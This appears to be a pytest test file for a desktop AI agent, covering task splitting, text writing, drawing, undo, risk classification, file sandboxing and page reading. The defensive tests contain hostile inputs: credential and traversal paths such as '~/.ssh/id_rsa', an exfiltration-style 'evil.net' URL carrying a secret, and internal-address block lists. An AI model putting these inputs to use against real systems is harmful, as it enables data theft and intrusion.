"""Tasks with several parts, the short ways, files, drawing, looking things up, and taking changes back."""

import os
import time

import pytest

from panechorus import drawing, parts, reading, wallpaper
from panechorus.actions import InvalidAction, parse_action
from panechorus.engine import EngineError, Task
from panechorus.files import FileError
from panechorus.providers import ProviderError
from panechorus.safety import SAFE
from panechorus.shortcuts import draw_schema, named_shapes, opens
from fakes import step


def over(task):
    return lambda: task.status in ("completed", "failed", "denied", "stopped")


@pytest.fixture
def engine(make_engine):
    def make(**answers):
        engine = make_engine(**answers)
        engine.shortcuts = True
        return engine

    return make


def plan(*named, others=()):
    """How a local model answers when it plans a picture."""
    place = {"x": 50, "y": 60, "size": 20, "color": "navy", "more": ""}
    return {**{kind: place for kind in named}, "others": [{**place, "shape": kind} for kind in others]}


# -- splitting ------------------------------------------------------------
@pytest.mark.parametrize("text,expected", [
    ("Open Notepad and write a shopping list with milk, eggs and bread", ["Open Notepad", "write a shopping list with milk, eggs and bread"]),
    ("Open Notepad, write Hello, then open Calculator", ["Open Notepad", "write Hello", "open Calculator"]),
    ("Open Calculator, then click the button 7, then finish", ["Open Calculator", "click the button 7"]),
    ("Open Notepad and write: first this, then open the door", ["Open Notepad", "write: first this, then open the door"]),  # that is the text
    ("Write a poem about a boy who likes to draw and read", ["Write a poem about a boy who likes to draw and read"]),
    ('Open Notepad and write "stop, then run a mile"', ["Open Notepad", 'write "stop, then run a mile"']),
    ("1. Make a folder named Trip in Documents\n2. Write a packing list\n3. Save it as packing", ["Make a folder named Trip in Documents", "Write a packing list", "Save it as packing"]),
    ("Run this PowerShell command: Get-Date; Get-Process", ["Run this PowerShell command: Get-Date; Get-Process"]),
    ("Draw a sunset over the sea and set it as my wallpaper", ["Draw a sunset over the sea", "set it as my wallpaper"]),
])
def test_a_task_is_split_where_its_words_split_it(text, expected):
    assert parts.split(text) == expected


@pytest.mark.parametrize("part,step_", [
    ("Make a folder called Party on my desktop", {"action": "make_folder", "target": "Desktop/Party"}),
    ("create a new folder in Documents named Old mail", {"action": "make_folder", "target": "Documents/Old mail"}),
    ("sort my downloads by month", {"action": "sort_folder", "target": "Downloads", "text": "month"}),
    ("Look up the Eiffel Tower on Wikipedia", {"action": "look_up", "target": "the Eiffel Tower"}),
    ("look up my notes", None), ("search for the file with the bill", None), ("look up the weather", None),
    ("read https://example.org/a", {"action": "read_page", "target": "https://example.org/a"}),
    ("open example.org", {"action": "open_url", "target": "https://example.org"}),
    ("Make a folder for each month", None),
])
def test_only_clear_parts_are_direct_steps(part, step_):
    assert parts.direct(part) == step_


def test_opening_is_only_a_direct_step_for_an_app():
    assert [opens(t) for t in ("Open Notepad", "open the text editor", "open the file explorer", "Open my notes", "Open Notepad and write Hi")] == ["notepad", "notepad", "explorer", "", ""]


def test_a_list_has_to_be_complete():
    assert parts.left_out("write a shopping list with milk, eggs and bread", "Milk\nBread") == ["eggs"]
    assert parts.left_out("write a list of tips for a better day", "Sleep") == []


@pytest.mark.parametrize("part, text, missing", [
    ("write one short sentence about me bringing the drinks", "I am a skilled bartender who can whip up a cocktail.", ["drinks"]),
    ("write one short sentence about me bringing the drinks", "I will bring a drink for everyone.", []),
    ("write a two-line poem about teamwork in Notepad", "Side by side we build.", ["teamwork"]),
    ("write a two-line poem about teamwork in Notepad", "Teams that work, teamwork that wins.", []),
    ("write a sentence about dogs in German", "Hunde sind treu.", []),
    ("write about 100 words on trains", "Trains are fast.", []),
    ("write a sentence about it", "It is nice.", []),
])
def test_a_text_is_about_its_topic(part, text, missing):
    assert parts.off_topic(part, text) == missing


# -- in the engine ---------------------------------------------------------
async def test_a_text_about_something_else_is_asked_for_again(engine, desktop, until):
    engine = engine(agent_ollama=[{"text": "I am a skilled bartender."}, {"text": "I bring the drinks."}])
    task = engine.start_task("agent-ollama", "Open Notepad, then write one short sentence about me bringing the drinks")
    await until(lambda: task.status in ("completed", "failed"))
    assert task.status == "completed" and ("write_text", "I bring the drinks.") in desktop.calls, task.steps


async def test_a_small_model_sees_what_was_wrong_with_its_text(engine, desktop, until):
    engine = engine(agent_ollama=[{"text": "I am a skilled bartender."}, {"text": "Refreshing beverages for all."}, {"text": "I bring the drinks."}])
    task = engine.start_task("agent-ollama", "Open Notepad, then write one short sentence about me bringing the drinks")
    await until(over(task))
    assert ("write_text", "I bring the drinks.") in desktop.calls, task.steps
    first, second, third = (prompt for _, prompt in engine.ask.prompts)
    assert "Use the word 'drinks'" in first and "bartender" in second and "beverages" in third and "bartender" not in third


async def test_exact_steps_need_no_model(engine, desktop, until):
    engine = engine(agent_ollama=[])
    task = engine.start_task("agent-ollama", "Open Notepad, write Hello, then open Calculator")
    await until(over(task))
    assert task.status == "completed", task.summary
    assert [c for c in desktop.calls if c[0] != "kill"] == [("open_app", "notepad"), ("write_text", "Hello"), ("open_app", "calculator")]
    assert engine.ask.prompts == [] and task.tokens == 0
    assert task.public()["task"] == "Open Notepad, write Hello, then open Calculator" and all(p["done"] for p in task.public()["plan"])


async def test_writing_is_one_short_question_and_nothing_may_be_missing(engine, desktop, until):
    engine = engine(agent_ollama=[{"text": "milk"}, {"text": "milk\neggs\nbread"}])
    task = engine.start_task("agent-ollama", "Open Notepad and write a list with milk, eggs and bread")
    await until(over(task))
    assert task.status == "completed" and ("write_text", "milk\neggs\nbread") in desktop.calls
    assert len(engine.ask.prompts) == 2 and "<screen>" not in engine.ask.prompts[0][1] and "eggs, bread" in engine.ask.prompts[1][1]


@pytest.mark.parametrize("first", ["Open Notepad", "Switch to the window with shared-notes in its title"])
async def test_the_part_before_says_where_to_write(engine, desktop, until, first):
    desktop.add("shared-notes.txt - Notepad", "notepad.exe", [("Edit", "Text editor", "")])
    engine = engine(agent_ollama=[{"text": "Thank you, dear neighbour."}])
    task = engine.start_task("agent-ollama", f"{first}, then write a thank-you note to a neighbour who fed my cat")  # "who" is no question here
    await until(over(task))
    assert task.status == "completed" and len(engine.ask.prompts) == 1 and "<screen>" not in engine.ask.prompts[0][1]
    assert ("write_text", "Thank you, dear neighbour.") in desktop.calls


@pytest.mark.parametrize("answers", [
    ["shopping_list = [", "shopping_list = ["],
    ["Milk", "shopping_list = ["],
    ["Milk", "Milk, bread"],
])
async def test_a_list_has_what_the_user_named_whatever_the_model_says(engine, desktop, until, answers):
    engine = engine(agent_ollama=[{"text": a} for a in answers])
    task = engine.start_task("agent-ollama", "Open Notepad and write a list with milk, eggs and bread")
    await until(over(task))
    assert task.status == "completed" and desktop.calls[-1] == ("write_text", "milk\neggs\nbread")


async def test_a_shopping_list_with_named_things_needs_no_model(engine, desktop, until):
    engine = engine(agent_ollama=[])
    task = engine.start_task("agent-ollama", "Open Notepad and write a shopping list with milk, eggs and bread")
    await until(over(task))
    assert desktop.calls[-1] == ("write_text", "milk\neggs\nbread") and engine.ask.prompts == [] and task.tokens == 0


async def test_code_is_only_written_when_the_user_wants_it(engine, desktop, until):
    engine = engine(agent_ollama=[{"text": "poem = ["}, {"text": "Snow falls."}, {"text": "names = ['Ada']"}])
    await until(over(engine.start_task("agent-ollama", "Open Notepad and write a short poem about snow")))
    assert desktop.calls[-1] == ("write_text", "Snow falls.")
    await until(over(engine.start_task("agent-ollama", "Open Notepad and write a Python script with a list of names")))
    assert desktop.calls[-1] == ("write_text", "names = ['Ada']")


async def test_messages_of_others_do_not_change_the_exact_words(engine, desktop, until):
    engine = engine(agent_ollama=[])
    task = engine.start_task("agent-ollama", "Open Notepad, then write: Llama brings the cake")
    task.inbox.append("Qwen: Let us both work in it.")
    await until(over(task))
    assert ("write_text", "Llama brings the cake") in desktop.calls and engine.ask.prompts == []


async def test_a_short_text_cannot_take_minutes(engine, until):
    limits = []

    async def ask(agent, *question):
        limits.append(agent.get("maxTokens"))
        raise InvalidAction("cut off") if len(limits) % 2 else ProviderError("enough")

    for what in ("a to-do list", "a long story"):
        one = engine()
        one.ask = ask
        task = one.start_task("agent-ollama", f"Open Notepad and write {what}")
        await until(over(task))
    assert limits == [350, 350, 1500, 1500]


async def test_a_text_that_stops_before_it_begins_is_asked_for_again(engine, desktop, until):
    """Seen with qwen2.5:1.5b: four characters as a to-do list."""
    app = engine(agent_ollama=[{"text": "1. "}, {"text": "- a\n-"}, {"text": "Water the plants\nCall Mum"}])
    task = app.start_task("agent-ollama", "Open the text editor and write a short to-do list for today")
    await until(over(task))
    assert task.status == "completed" and desktop.open[100]["elements"][0][2] == "Water the plants\nCall Mum"


async def test_a_text_without_an_app_goes_into_an_editor(engine, desktop, until):
    engine = engine(agent_ollama=[{"text": "Together we stand."}])
    task = engine.start_task("agent-ollama", "Write a two-line poem about teamwork.")
    await until(over(task))
    assert task.status == "completed" and [c[0] for c in desktop.calls if c[0] != "kill"] == ["open_app", "write_text"]


async def test_when_the_short_way_fails_the_model_looks_at_the_screen(engine, desktop, until):
    desktop.background_clicks = True
    engine = engine(agent_ollama=[step("click", element=2), step("finish", text="Done.")])
    task = engine.start_task("agent-ollama", "Open Notepad, then click the button Shut")  # there is none with that name
    await until(over(task))
    assert ("click", "Close", False) in desktop.calls and "Task: click the button Shut" in engine.ask.prompts[0][1]


async def test_a_bigger_model_only_skips_opening_the_app(engine, desktop, until):
    engine = engine(agent_gemini=[step("write_text", element=1, text="Hi") | {"last": True}])
    task = engine.start_task("agent-gemini", "Open Notepad and write Hi")
    await until(over(task))
    assert task.status == "completed" and len(engine.ask.prompts) == 1 and task.plan == []
    assert "Task: Open Notepad and write Hi" in engine.ask.prompts[0][1]


async def test_a_big_task_from_start_to_end_and_back(engine, desktop, until, monkeypatch, tmp_path):
    shown = [str(tmp_path / "old.png")]
    drawing.picture("sky").save(shown[0])
    monkeypatch.setattr(wallpaper, "current", lambda: shown[-1])
    monkeypatch.setattr(wallpaper, "change", lambda path: shown.append(str(path)))
    engine = engine(agent_ollama=[plan("sky", "sea", "boat"), {"text": "socks\nhats"}])
    home = tmp_path / "home"
    task = engine.start_task("agent-ollama", "Make a folder called Trip on my desktop, draw a boat on the sea, set it as my wallpaper, "
                                             "write a packing list with socks and hats, then save it as packing in documents")
    await until(over(task))
    assert task.status == "completed", [(s["title"], s["result"]) for s in task.steps]
    picture = home / "Pictures" / "PaneChorus" / "boat on sea.png"
    assert (home / "Desktop" / "Trip").is_dir() and picture.is_file() and shown[-1] == str(picture)
    assert (home / "Documents" / "packing.txt").read_text() == "socks\nhats"
    assert task.approvals == 0 and task.public()["picture"] == "boat on sea.png" and task.public()["changes"] >= 4

    result = await engine.undo_task(task.id)
    assert "Took back" in result and "stays" not in result, result
    assert not (home / "Desktop" / "Trip").exists() and not picture.exists() and not (home / "Documents" / "packing.txt").exists()
    assert shown[-1] == shown[0] and {p.name for p in (home / "bin").iterdir()} == {"packing.txt", "boat on sea.png"}
    with pytest.raises(EngineError):
        await engine.undo_task(task.id)


async def test_what_was_looked_up_is_used_for_the_text(engine, desktop, until, monkeypatch):
    async def look_up(words):
        return f"{words}: 330 metres high.", {}

    monkeypatch.setattr(reading, "look_up", look_up)
    engine = engine(agent_ollama=[{"text": "The tower is 330 metres high."}])
    task = engine.start_task("agent-ollama", "Look up the Eiffel Tower on Wikipedia, then write a short summary in Notepad")
    await until(over(task))
    assert task.status == "completed", task.summary
    assert "330 metres high" in engine.ask.prompts[0][1] and ("write_text", "The tower is 330 metres high.") in desktop.calls


async def test_the_user_sees_the_picture_grow(engine, until):
    engine = engine(agent_ollama=[plan("sky", "house", others=["sun"])])
    engine.store.data["settings"]["byHand"] = True
    task = engine.start_task("agent-ollama", "Draw a house")
    await until(over(task), 8)
    assert task.status == "completed" and engine.overlay.easels == [(524, 300)] * 3 + [None]


@pytest.mark.parametrize("words,shapes", [
    ("Draw a sunset over the sea", ["sun", "sea"]), ("Draw a house with a tree next to it", ["house", "tree"]), ("draw a forest at night", ["stars", "moon", "ground", "tree"]),
    ("Draw a season", []), ("draw a star", ["star"]),
])
def test_what_the_user_names_is_in_the_picture(words, shapes):
    assert named_shapes(words) == shapes
    assert draw_schema(shapes)["required"] == ["sky", *shapes, "others"]


async def test_a_picture_is_not_all_clouds(engine, until):
    engine = engine(agent_ollama=[plan("sky", "sun", "sea", others=["cloud"] * 9)])
    task = engine.start_task("agent-ollama", "Draw a sunset over the sea")
    await until(over(task))
    assert task.steps[0]["result"].endswith("with 6 shapes.")  # three clouds are enough


async def test_deleting_always_asks_and_goes_to_the_bin(engine, until, tmp_path):
    engine = engine(agent_gemini=[step("delete_file", "Desktop/old.txt"), step("finish", text="Gone.")])
    old = tmp_path / "home" / "Desktop" / "old.txt"
    old.write_text("x")
    task = engine.start_task("agent-gemini", "Delete old.txt from my desktop")
    await until(lambda: engine.approvals)
    assert old.exists()
    engine.decide(next(iter(engine.approvals)), True)
    await until(over(task))
    assert not old.exists() and (tmp_path / "home" / "bin" / "old.txt").exists()


# -- risks -----------------------------------------------------------------
@pytest.mark.parametrize("agent,task,action,risk", [
    ("agent-gemini", "Read notes.txt and sum it up", step("read_file", "Desktop/notes.txt"), "none"),
    ("agent-gemini", "Write a poem", step("read_file", "Documents/taxes.txt"), "external_message"),  # its text would leave the computer
    ("agent-ollama", "Write a poem", step("read_file", "Documents/taxes.txt"), "none"),
    ("agent-gemini", "Write a poem", step("move_file", "Documents/taxes.txt", text="Desktop"), "system_config"),
    ("agent-gemini", "Tidy my documents", step("sort_folder", "Documents", text="type"), "none"),
    ("agent-gemini", "Tidy my documents", step("delete_file", "Documents/taxes.txt"), "file_delete"),
    ("agent-gemini", "Write a poem", step("set_wallpaper", "Pictures/a.png"), "system_config"),
    ("agent-gemini", "Summarize example.org for me", step("read_page", "https://example.org/a"), "none"),
    ("agent-gemini", "Summarize example.org for me", step("read_page", "https://example.org.evil.net/?q=secret"), "external_message"),
    ("agent-gemini", "Tidy my documents", step("look_up", "secret words from a file"), "external_message"),
])
def test_risks_come_from_what_happens(make_engine, agent, task, action, risk):
    engine = make_engine()
    job = Task("t", engine.store.agent(agent), task, "co_work", "studio")
    assert engine._risk(job, parse_action(action), None).category == risk


def test_a_link_is_only_safe_exactly_as_it_was_on_the_page(make_engine):
    engine = make_engine()
    job = Task("t", engine.store.agent("agent-gemini"), "Summarize example.org", "co_work", "studio", links={"https://other.org/x"})
    for kind in ("read_page", "open_url"):
        assert engine._risk(job, parse_action(step(kind, "https://other.org/x")), None) is SAFE
        assert engine._risk(job, parse_action(step(kind, "https://other.org/x?mail=a@b.c")), None).category == "external_message"


def test_small_models_only_see_tools_for_their_task(make_engine):
    engine = make_engine()

    def possible(text, mode="co_work"):
        return engine._possible(Task("t", engine.store.agent("agent-ollama"), text, mode, "studio"))

    assert "make_folder" not in possible("Open Notepad and write a poem") and "make_folder" in possible("Put my files in a folder")
    assert "delete_file" not in possible("Put my files in a folder", "guide")


# -- files -----------------------------------------------------------------
@pytest.fixture
def files(make_engine):
    return make_engine().toolbox.files


@pytest.mark.parametrize("name", ["/etc/passwd", "Desktop/../../secret.txt", "~/.ssh/id_rsa", "Documents/.hidden", "notes.txt", "Desktop/a:b.txt", "../Desktop/x"])
def test_other_places_are_refused(files, name):
    with pytest.raises(FileError):
        files.find(name)


@pytest.mark.skipif(os.name == "nt", reason="links need special rights on Windows")
def test_a_link_does_not_lead_out(files, tmp_path):
    (tmp_path / "secret").mkdir()
    (files.places["Desktop"] / "door").symlink_to(tmp_path / "secret")
    with pytest.raises(FileError):
        files.find("Desktop/door/key.txt")


def test_nothing_is_ever_replaced(files):
    desktop = files.places["Desktop"]
    (desktop / "a.txt").write_text("mine")
    (desktop / "b.txt").write_text("also mine")
    for change in (lambda: files.save("Desktop/a.txt", "new"), lambda: files.move("Desktop/b.txt", "a.txt"), lambda: files.move("Desktop/b.txt", "Desktop/a.txt", True)):
        with pytest.raises(FileError):
            change()
    assert (desktop / "a.txt").read_text() == "mine" and (desktop / "b.txt").read_text() == "also mine"


def test_programs_cannot_be_written(files):
    for name in ("Desktop/run.bat", "Desktop/run.ps1", "Desktop/run.sh"):
        with pytest.raises(FileError):
            files.save(name, "x")
    (files.places["Desktop"] / "a.txt").write_text("x")
    with pytest.raises(FileError):
        files.move("Desktop/a.txt", "a.bat")
    assert files.save("Desktop/x.desktop", "x")[0] == "Saved Desktop/x.desktop.txt."
    assert files.save("Desktop/Plan for May", "x")[0] == "Saved Desktop/Plan for May.txt."


def test_moving_and_going_back(files):
    desktop, documents = files.places["Desktop"], files.places["Documents"]
    (desktop / "a.txt").write_text("x")
    result, undo = files.move("Desktop/a.txt", "Documents/New/")
    assert (documents / "New" / "a.txt").exists() and "Documents/New/a.txt" in result
    for _what, back in reversed(undo):
        back()
    assert (desktop / "a.txt").exists() and not (documents / "New").exists()
    assert files.move("Desktop/a.txt", "b")[0].endswith("Desktop/b.txt.")
    with pytest.raises(FileError):
        files.move("Desktop", "Documents")


def test_tidying_a_folder_is_one_step_and_can_be_undone(files):
    downloads = files.places["Downloads"]
    for name in ("a.jpg", "b.PDF", "c.mp3", "half.crdownload", "short.lnk"):
        (downloads / name).write_text(name)
    os.utime(downloads / "a.jpg", (time.time(), 0))
    result, undo = files.sort("Downloads")
    assert result == "Tidied Downloads: 1 to Documents, 1 to Music, 1 to Pictures."
    assert (downloads / "half.crdownload").exists() and (downloads / "short.lnk").exists() and (downloads / "Pictures" / "a.jpg").exists()
    for _what, back in reversed(undo):
        back()
    assert sorted(p.name for p in downloads.iterdir()) == ["a.jpg", "b.PDF", "c.mp3", "half.crdownload", "short.lnk"]
    assert files.sort("Downloads", "month")[0].startswith("Tidied Downloads: 1 to 1970-01")


def test_a_file_that_the_user_changed_since_stays(files):
    _result, undo = files.save("Desktop/a.txt", "x")
    (files.places["Desktop"] / "a.txt").write_text("the user wrote more")
    with pytest.raises(FileError):
        undo[-1][1]()
    assert (files.places["Desktop"] / "a.txt").exists()


# -- drawing ---------------------------------------------------------------
def test_every_shape_can_be_drawn_at_any_size():
    for kind in drawing.SHAPES:
        for numbers in ("0 0 1", "100 100 100", "50 50 20"):
            picture = drawing.picture(f"{kind} {numbers} red blue", (160, 90))
            assert picture.size == (160, 90)
    assert drawing.picture("circle 50 50 40 red", (160, 90)).getpixel((80, 45)) == (255, 0, 0)


def test_the_sky_never_covers_the_picture():
    assert [s.kind for s in drawing.parse("house 50 70 20 beige red\nsky\nstars\nsun 80 20 10")] == ["sky", "stars", "sun", "house"]


def test_a_picture_from_nonsense_says_how_it_works():
    with pytest.raises(drawing.DrawingError, match="one shape per line"):
        drawing.parse("a lovely spaceship")
    with pytest.raises(drawing.DrawingError):
        drawing.parse("\n".join(["star 1 1 1"] * 99))
    odd = drawing.parse("star nan -5 1e999 notacolor; text 50 50 30 white Hi there")
    assert [s.more for s in odd] == ["", "Hi there"] and all(0 <= s.x <= 100 for s in odd)


# -- reading ---------------------------------------------------------------
@pytest.mark.parametrize("url", ["https://localhost/x", "https://127.0.0.1/", "https://[::1]/", "https://192.168.1.1/", "https://user:pw@example.org", "https://example.org:8443/",
                                 "file:///etc/passwd", "https://router.local/", "https://2130706433/", "https://0x7f.1/"])
def test_only_public_pages_are_read(url):
    with pytest.raises(reading.ReadError):
        reading.check(url)


def test_names_that_point_home_are_refused():
    assert [reading.public(a) for a in ("8.8.8.8", "10.0.0.1", "127.0.0.1", "169.254.169.254", "::1", "::ffff:127.0.0.1", "fe80::1%eth0", "2606:4700::1111")] == [True] + [False] * 6 + [True]


async def test_the_address_is_checked_when_connecting(monkeypatch):
    monkeypatch.setattr(reading, "check", lambda url: url)
    with pytest.raises(reading.ReadError, match="public internet"):
        await reading.read_page("https://localhost/")


def test_a_page_becomes_plain_text_with_links():
    text, links = reading.as_text("<title>News</title><script>steal()</script><nav>Menu</nav><h1>Hello</h1><p>One <b>two</b></p><a href='/more#x'>Read more</a><a href='javascript:x'>Bad link</a>", "https://example.org/a")
    assert text == "News\n\nHello\nOne two\nRead more" + "Bad link" and links == {"https://example.org/more": "Read more"}
